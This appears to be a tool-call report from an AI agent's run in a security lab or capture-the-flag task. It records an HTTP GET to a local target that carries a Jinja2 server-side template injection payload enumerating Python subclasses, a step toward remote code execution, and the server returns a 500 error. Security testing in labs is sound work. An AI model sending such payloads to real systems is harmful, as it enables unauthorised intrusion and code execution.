# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_rce_self_subclasses_enume
- **Call ID**: 3EL7SJ83haq7l0zMqcUzwEBcE2q

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: subclasses
method: GET
query-params: error_type={{self.__class__.__bases__[0].__subclasses__()}}&error_message=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/error)
[info] request packet (341 bytes):
GET /error?error_type=%7B%7Bself.__class__.__bases__%5B0%5D.__subclasses__%28%29%7D%7D&error_message=test HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 163ns, connect: 150.341µs, server: 3.786169ms, total: 4.20837ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:341] saved to /home/djx/yakit-projects/temp/http-request-1503912642.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-2245927065.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 05:26:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: subclasses
``````````

## STDERR

(empty)
